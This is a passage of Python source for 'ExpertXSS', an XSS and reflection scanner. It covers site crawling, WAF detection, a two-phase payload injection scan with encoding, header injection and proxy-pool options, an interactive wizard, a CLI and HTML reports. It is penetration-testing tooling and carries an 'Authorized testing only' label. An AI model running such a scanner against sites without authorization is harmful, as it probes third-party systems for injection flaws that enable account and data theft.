        head = f"<title>{APP_NAME} v{APP_VERSION} Report</title>"
        body = f"""
<h1>{APP_NAME} <span style="color:#7aa2ff">v{APP_VERSION}</span></h1>
<p class="sub">Authorized testing only · Target: <b>{html.escape(str(self.meta.get('target','n/a')))}</b>
 · {html.escape(str(self.meta.get('targets','?')))} target(s) · Generated {time.ctime()}</p>
<div class="cards">
  <div class="card"><div class="l">High</div><div class="n" style="color:#ff6b81">{c['High']}</div>{bar('#ff6b81')}</div>
  <div class="card"><div class="l">Medium</div><div class="n" style="color:#ffd166">{c['Medium']}</div>{bar('#ffd166')}</div>
  <div class="card"><div class="l">Low</div><div class="n" style="color:#5bc0eb">{c['Low']}</div>{bar('#5bc0eb')}</div>
  <div class="card"><div class="l">Info</div><div class="n" style="color:#9aa3c7">{c['Info']}</div>{bar('#4a5680')}</div>
  <div class="card"><div class="l">Total</div><div class="n">{len(self.findings)}</div>{bar('#7aa2ff')}</div>
</div>
<div class="controls">
  <input type="text" id="q" placeholder="Filter by URL, param, payload, note…" onkeyup="applyFilter()">
  <select id="sev" onchange="applyFilter()">
    <option value="">All severities</option>
    <option value="High">High</option><option value="Medium">Medium</option>
    <option value="Low">Low</option><option value="Info">Info</option>
  </select>
</div>
<table>
  <thead><tr><th>#</th><th>Severity</th><th>Conf.</th><th>Method</th><th>Loc</th><th>Param</th>
  <th>Ctx</th><th>Reflected</th><th>Status</th><th>Payload</th></tr></thead>
  <tbody>
  {''.join(rows) if rows else '<tr><td colspan="10">No findings</td></tr>'}
  </tbody>
</table>
<p class="foot">{APP_NAME} v{APP_VERSION} — heuristic results; manually confirm before reporting.</p>
"""
        doc = f"<!doctype html>\n<html lang='en'><head><meta charset='utf-8'>" \
              f"<meta name='viewport' content='width=device-width,initial-scale=1'>" \
              f"{head}{css}{script}</head><body>{body}</body></html>"
        with open(path, 'w', encoding='utf-8') as f:
            f.write(doc)
        log_ok(f"[+] HTML report saved → {path}")

    # ---------- console ----------
    def print_summary(self):
        c = self.counts()
        log_info("\n" + "═" * 64)
        log_info(f"  SCAN SUMMARY — {len(self.findings)} finding(s)")
        log_info("═" * 64)
        parts = [
            _c(f"High {c['High']}", SEVERITY_COLOR['High']),
            _c(f"Medium {c['Medium']}", SEVERITY_COLOR['Medium']),
            _c(f"Low {c['Low']}", SEVERITY_COLOR['Low']),
            _c(f"Info {c['Info']}", SEVERITY_COLOR['Info']),
        ]
        with print_lock:
            print("  " + "   ".join(parts))
            print()
        if not self.findings:
            log_warn("  No reflections / XSS indicators found.")
            return
        # aligned table
        header = f"  {'#':>2}  {'SEV':<6} {'CONF':<9} {'METHOD':<6} {'LOC':<7} {'PARAM':<14} {'CTX':<5} {'REF':<10} URL"
        with print_lock:
            print(_c(header, Style.DIM + Fore.WHITE))
            for i, f in enumerate(self.sorted_findings(), 1):
                sev = _c(f"{f.severity:<6}", SEVERITY_COLOR.get(f.severity, ""))
                line = (f"  {i:>2}  {sev} {f.confidence:<9} {f.method:<6} {f.location:<7} "
                        f"{trim(f.param,14):<14} {f.context:<5} {f.reflected:<10} {trim(f.url, 60)}")
                print(line)
        log_info("═" * 64)


# --------------------------------------------------------------------------------------
# WAF check (lightweight)
# --------------------------------------------------------------------------------------

def check_waf(session: SessionManager, url: str) -> bool:
    waf_signs = ["403 forbidden", "cloudflare", "aws waf", "access denied", "akamaighost", "sucuri",
                 "request blocked", "attention required"]
    header_keys = ["X-WAF", "CF-RAY", "X-Sucuri-ID", "X-Akamai-Transformed"]
    try:
        r = session.get(url)
        body = r.text.lower()
        if any(sig in body for sig in waf_signs):
            log_warn("[waf] Response content suggests a WAF/CDN is present.")
            return True
        hit = [h for h in header_keys if h in r.headers]
        if hit:
            log_warn(f"[waf] WAF-related headers detected: {', '.join(hit)}")
            return True
        log_verbose("[waf] No obvious WAF signatures detected.")
    except requests.RequestException:
        log_warn("[waf] Check failed; proceeding anyway.")
    return False


# --------------------------------------------------------------------------------------
# Orchestration
# --------------------------------------------------------------------------------------

def build_targets(args: argparse.Namespace, session: SessionManager,
                  dom: bool = True) -> Tuple[List[Target], List[Finding]]:
    targets: List[Target] = []
    extra: List[Finding] = []
    if args.crawl:
        log_info(f"[crawl] Crawling {args.url} (max_pages={args.max_pages}, depth={args.max_depth})")
        crawler = Crawler(
            base_url=args.url, session=session,
            respect_robots=not args.ignore_robots,
            max_pages=args.max_pages, max_depth=args.max_depth,
            allow_external=args.allow_external, dom=dom,
        )
        targets.extend(crawler.crawl())
        extra.extend(crawler.dom_findings)
    else:
        p = urllib.parse.urlparse(args.url)
        q = urllib.parse.parse_qs(p.query, keep_blank_values=True)
        if q:
            params = {k: (v[0] if v else '') for k, v in q.items()}
            location = "query"
        elif args.method.upper() == "POST" and args.data:
            body = urllib.parse.parse_qs(args.data, keep_blank_values=True)
            params = {k: (v[0] if v else '') for k, v in body.items()}
            location = "body"
        elif args.param:
            params = {args.param: ""}
            location = "body" if args.method.upper() == "POST" else "query"
        else:
            params = {}
            location = "query"
        targets.append(Target(url=args.url, method=args.method.upper(), params=params, location=location))
    return targets, extra


def run_scan(args: argparse.Namespace):
    global _marker_prefix
    if getattr(args, "marker_prefix", None):
        _marker_prefix = args.marker_prefix

    # Proxies
    proxies = None
    if args.proxy_list:
        try:
            with open(args.proxy_list, 'r', encoding='utf-8') as f:
                pool = [ln.strip() for ln in f if ln.strip()]
            if pool:
                pick = random.choice(pool)
                proxies = {"http": pick, "https": pick}
                log_warn(f"[proxy] Using proxy pool ({len(pool)}); current: {pick}")
        except Exception as e:
            log_warn(f"[proxy] Failed to load proxy list: {e}")
    elif args.proxy:
        proxies = {"http": args.proxy, "https": args.proxy}
        try:
            requests.get("http://example.com", proxies=proxies, timeout=5)
            log_ok(f"[proxy] {args.proxy} OK")
        except Exception:
            log_warn("[proxy] Proxy failed. Disabling.")
            proxies = None

    uas = get_user_agents()
    payloads = get_xss_payloads(args.payload_file)
    if args.max_payloads:
        payloads = payloads[: args.max_payloads]

    session = SessionManager(
        proxies=proxies, cookies=args.cookie, headers=args.header or [], uas=uas,
        timeout=args.timeout, rate=args.rate, retries=args.retries, backoff=args.backoff,
    )

    if not getattr(args, "no_waf_check", False):
        check_waf(session, args.url)

    dom_enabled = not getattr(args, "no_dom_scan", False)
    targets, extra_findings = build_targets(args, session, dom=dom_enabled)
    if not targets and not extra_findings:
        log_warn("[!] No targets discovered. Nothing to scan.")
        return

    meta = {
        "app": f"{APP_NAME} v{APP_VERSION}", "target": args.url, "targets": len(targets),
        "crawl": bool(args.crawl), "encode": args.encode, "payloads": len(payloads),
        "started": time.ctime(),
    }
    reporter = Reporter(meta=meta)
    reporter.extend(extra_findings)
    # During crawl the crawler already DOM-scans every page, so don't repeat it per target.
    scanner = Scanner(session=session, encode_mode=args.encode, delay=args.delay,
                      dom=dom_enabled and not args.crawl)

    interrupted = False
    try:
        # ---- Phase 1: reflection discovery (+ DOM scan) ----
        log_info(f"[phase 1] Reflection discovery across {len(targets)} target(s)")
        with concurrent.futures.ThreadPoolExecutor(max_workers=args.concurrency) as ex:
            futs = {ex.submit(scanner.discover, t): t for t in targets}
            if args.test_headers:
                for t in targets:
                    futs[ex.submit(scanner.header_injection, t.url, t.method, t.params)] = t
            for fut in tqdm(concurrent.futures.as_completed(futs), total=len(futs),
                            desc="Reflect", unit="req", disable=_verbosity < LVL_NORMAL):
                reporter.extend(fut.result() or [])

        reflecting = [t for t in targets if t.reflecting_params]
        log_info(f"[phase 1] {len(reflecting)} target(s) showed reflections")

        # ---- Phase 2: targeted payload testing ----
        scope = targets if args.full else reflecting
        if not scope:
            log_warn("[phase 2] No reflecting parameters; skipping payload phase "
                     "(use --full to force-test every parameter).")
        else:
            jobs = []
            for t in scope:
                pnames = (t.reflecting_params or list(t.params.keys()) or ["_"]) if not args.full \
                    else (list(t.params.keys()) or ["_"])
                for pname in pnames:
                    for pl in payloads:
                        jobs.append((t, pname, pl))
            log_info(f"[phase 2] Targeted payload testing — {len(jobs)} request(s)")

            stop_params: Set[Tuple[str, str]] = set()
            stop_lock = threading.Lock()

            def worker(job):
                t, pname, pl = job
                if args.stop_on_first:
                    with stop_lock:
                        if (t.url, pname) in stop_params:
                            return None
                res = scanner.test_payload(t.url, t.method, pname, t.params, t.location, pl)
                if res and args.stop_on_first and res.severity in ("High", "Medium"):
                    with stop_lock:
                        stop_params.add((t.url, pname))
                return res

            with concurrent.futures.ThreadPoolExecutor(max_workers=args.concurrency) as ex:
                futs = [ex.submit(worker, j) for j in jobs]
                for fut in tqdm(concurrent.futures.as_completed(futs), total=len(futs),
                                desc="Payloads", unit="case", disable=_verbosity < LVL_NORMAL):
                    res = fut.result()
                    if res and reporter.add(res):
                        col = SEVERITY_COLOR.get(res.severity, "")
                        log_ok(_c(f"[hit:{res.severity}] {res.method} {res.location}:{res.param} "
                                  f"({res.context}/{res.reflected}) @ {trim(res.url, 70)}", col))
    except KeyboardInterrupt:
        interrupted = True
        log_warn("\n[!] Interrupted by user — saving partial results…")
    finally:
        meta["finished"] = time.ctime()
        meta["interrupted"] = interrupted
        if args.output:
            reporter.to_json(args.output)
        if args.csv:
            reporter.to_csv(args.csv)
        if args.md:
            reporter.to_md(args.md)
        if args.html:
            reporter.to_html(args.html)
        reporter.print_summary()


# --------------------------------------------------------------------------------------
# Interactive wizard
# --------------------------------------------------------------------------------------

def _ask(prompt: str, default: Optional[str] = None) -> str:
    suffix = f" {_c('[' + default + ']', Style.DIM)}" if default else ""
    try:
        val = input(_c(f"  ? ", Fore.MAGENTA + Style.BRIGHT) + f"{prompt}{suffix}: ").strip()
    except EOFError:
        val = ""
    return val or (default or "")


def _ask_bool(prompt: str, default: bool = False) -> bool:
    d = "Y/n" if default else "y/N"
    val = _ask(f"{prompt} ({d})", "").lower()
    if not val:
        return default
    return val in ("y", "yes", "1", "true")


def _ask_choice(prompt: str, choices: List[str], default: str) -> str:
    val = _ask(f"{prompt} ({'/'.join(choices)})", default).lower()
    return val if val in choices else default


def run_wizard() -> argparse.Namespace:
    a = default_args()
    print(_c("\n  ── Interactive Wizard ──────────────────────────────────", Fore.MAGENTA + Style.BRIGHT))
    print(_c("  Press Enter to accept the [default]. Ctrl-C to abort.\n", Style.DIM))

    a.url = normalize_url(_ask("Target URL (e.g. https://site.tld/search?q=1)"))
    while not a.url:
        log_err("  A target URL is required.")
        a.url = normalize_url(_ask("Target URL"))

    a.crawl = _ask_bool("Crawl the site to discover URLs & forms?", default=False)
    if a.crawl:
        a.max_pages = int(_ask("Max pages to crawl", str(a.max_pages)) or a.max_pages)
        a.max_depth = int(_ask("Max crawl depth", str(a.max_depth)) or a.max_depth)
        a.ignore_robots = _ask_bool("Ignore robots.txt?", default=False)
        a.allow_external = _ask_bool("Follow external domains?", default=False)
    else:
        a.method = _ask_choice("HTTP method", ["get", "post"], "get").upper()
        if a.method == "POST":
            a.data = _ask("POST body (a=b&c=d), or leave blank", "") or None
        if "?" not in a.url and not a.data:
            a.param = _ask("Parameter name to test", a.param)

    a.cookie = _ask("Cookie header (a=b; c=d), or blank", "") or None
    hdr = _ask("Extra header 'Name: value', or blank", "")
    a.header = [hdr] if hdr else []

    a.test_headers = _ask_bool("Test header-based reflection (Referer/XFF/…)?", default=False)
    a.encode = _ask_choice("Encode payloads", ["none", "url", "base64", "double-url", "html"], "none")
    a.encode = None if a.encode == "none" else a.encode
    a.full = _ask_bool("Force-test every param (skip reflection filter)?", default=False)
    a.stop_on_first = _ask_bool("Stop testing a param after first strong hit?", default=True)

    a.concurrency = int(_ask("Concurrent workers", str(a.concurrency)) or a.concurrency)
    mp = _ask("Max payloads per param (blank = all)", "")
    a.max_payloads = int(mp) if mp.isdigit() else None
    rate = _ask("Rate limit req/sec (0 = unlimited)", str(a.rate))
    try:
        a.rate = float(rate)
    except ValueError:
        pass
    a.proxy = _ask("Proxy (http://… or socks5h://…), or blank", "") or None

    if _ask_bool("Save reports?", default=True):
        base = _ask("Report base name", "expertxss_report")
        a.html = f"{base}.html"
        a.output = f"{base}.json"
        if _ask_bool("Also write CSV?", default=False):
            a.csv = f"{base}.csv"
        if _ask_bool("Also write Markdown?", default=False):
            a.md = f"{base}.md"

    print()
    log_info("[wizard] Configuration complete. Starting scan…")
    return a


# --------------------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------------------

def default_args() -> argparse.Namespace:
    """A Namespace pre-filled with every default the scanner expects (used by the wizard)."""
    return argparse.Namespace(
        url="", method="GET", param="q", data=None,
        crawl=False, max_pages=150, max_depth=2, allow_external=False, ignore_robots=False,
        timeout=12.0, rate=0.0, retries=2, backoff=0.7, proxy=None, proxy_list=None,
        header=[], cookie=None,
        encode=None, delay=0.0, concurrency=6, max_payloads=None, test_headers=False,
        full=False, stop_on_first=False, marker_prefix=DEFAULT_MARKER_PREFIX,
        no_dom_scan=False, no_waf_check=False,
        payload_file=None, log=None,
        output=None, csv=None, html=None, md=None,
        wizard=False, verbose=0, quiet=False, debug=False, no_color=False,
    )


def build_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(
        prog="ExpertXSS.py",
        description=f"{APP_NAME} v{APP_VERSION} — Enhanced XSS & Reflection Scanner",
        epilog="Run with no URL (on a terminal) or --wizard to launch interactive mode.",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    ap.add_argument("-u", "--url", help="Target URL (seed for crawl or single target)")
    ap.add_argument("-m", "--method", default="GET", choices=["GET", "POST"], help="HTTP method for direct mode")
    ap.add_argument("-p", "--param", default="q", help="Param name for single-target mode if URL has none")
    ap.add_argument("--data", help="POST body template, e.g. 'a=b&c=d'")
    ap.add_argument("--wizard", action="store_true", help="Launch the interactive configuration wizard")
    ap.add_argument("-V", "--version", action="version", version=f"{APP_NAME} {APP_VERSION}")

    g = ap.add_argument_group("crawl")
    g.add_argument("--crawl", action="store_true", help="Enable crawler to discover URLs & forms")
    g.add_argument("--max-pages", type=int, default=150, help="Maximum pages to crawl")
    g.add_argument("--max-depth", type=int, default=2, help="Maximum crawl depth")
    g.add_argument("--allow-external", action="store_true", help="Follow external domains")
    g.add_argument("--ignore-robots", action="store_true", help="Ignore robots.txt")

    g = ap.add_argument_group("network")
    g.add_argument("--timeout", type=float, default=12.0, help="HTTP timeout (s)")
    g.add_argument("--rate", type=float, default=0.0, help="Requests/sec cap (0 = unlimited)")
    g.add_argument("--retries", type=int, default=2, help="Retry attempts on network errors")
    g.add_argument("--backoff", type=float, default=0.7, help="Backoff factor between retries")
    g.add_argument("--proxy", help="Proxy e.g. http://127.0.0.1:8080 or socks5h://127.0.0.1:9050")
    g.add_argument("--proxy-list", help="File with proxies (one per line)")
    g.add_argument("--header", action="append", help="Custom header 'Name: value' (repeatable)")
    g.add_argument("--cookie", help="Cookie string 'a=b; c=d'")

    g = ap.add_argument_group("testing")
    g.add_argument("--encode", choices=["url", "base64", "double-url", "html"], help="Encode injected values")
    g.add_argument("--delay", type=float, default=0.0, help="Delay between requests (s)")
    g.add_argument("--concurrency", type=int, default=6, help="Concurrent workers")
    g.add_argument("--max-payloads", type=int, help="Limit payloads per param (speeds up scans)")
    g.add_argument("--test-headers", action="store_true", help="Try header-based reflection")
    g.add_argument("--full", action="store_true", help="Test every param even without phase-1 reflection")
    g.add_argument("--stop-on-first", action="store_true", help="Stop a param after its first strong hit")
    g.add_argument("--marker-prefix", default=DEFAULT_MARKER_PREFIX, help="Reflection marker prefix")
    g.add_argument("--no-dom-scan", action="store_true", help="Disable DOM-sink heuristic scan")
    g.add_argument("--no-waf-check", action="store_true", help="Skip the lightweight WAF check")
    g.add_argument("--payload-file", help="Custom payload file path")

    g = ap.add_argument_group("output")
    g.add_argument("--output", help="Save findings to JSON file")
    g.add_argument("--csv", help="Save findings to CSV file")
    g.add_argument("--html", help="Save a self-contained HTML report")
    g.add_argument("--md", help="Save a Markdown report")
    g.add_argument("--log", help="Plain-text log file path")
    g.add_argument("-v", "--verbose", action="count", default=0, help="Verbose output (-vv for more)")
    g.add_argument("-q", "--quiet", action="store_true", help="Only show errors and final summary")
    g.add_argument("--debug", action="store_true", help="Debug-level output")
    g.add_argument("--no-color", action="store_true", help="Disable colored output")
    return ap


def main():
    global _log_fh
    ap = build_parser()
    args = ap.parse_args()

    # Verbosity & color
    if args.no_color or not sys.stdout.isatty():
        set_color(args.no_color)
    if args.debug:
        set_verbosity(LVL_DEBUG)
    elif args.quiet:
        set_verbosity(LVL_QUIET)
    elif args.verbose >= 1:
        set_verbosity(LVL_VERBOSE)

    if args.log:
        try:
            _log_fh = open(args.log, "a", encoding="utf-8")
            logging.basicConfig(filename=args.log, level=logging.INFO, format="%(asctime)s - %(message)s")
            logging.info("ExpertXSS started")
        except Exception as e:
            log_warn(f"[log] Could not open log file: {e}")

    if _verbosity >= LVL_NORMAL:
        print(banner())

    # Wizard: explicit flag, or no URL on an interactive terminal
    if args.wizard or (not args.url and sys.stdin.isatty()):
        try:
            args = run_wizard()
        except KeyboardInterrupt:
            log_warn("\n[!] Wizard aborted.")
            return

    if not args.url:
        ap.error("a target URL is required (use -u/--url or --wizard)")

    args.url = normalize_url(args.url)

    try:
        run_scan(args)
    except KeyboardInterrupt:
        log_warn("Interrupted by user")
    finally:
        if _log_fh:
            try:
                _log_fh.close()
            except Exception:
                pass


if __name__ == "__main__":
    main()
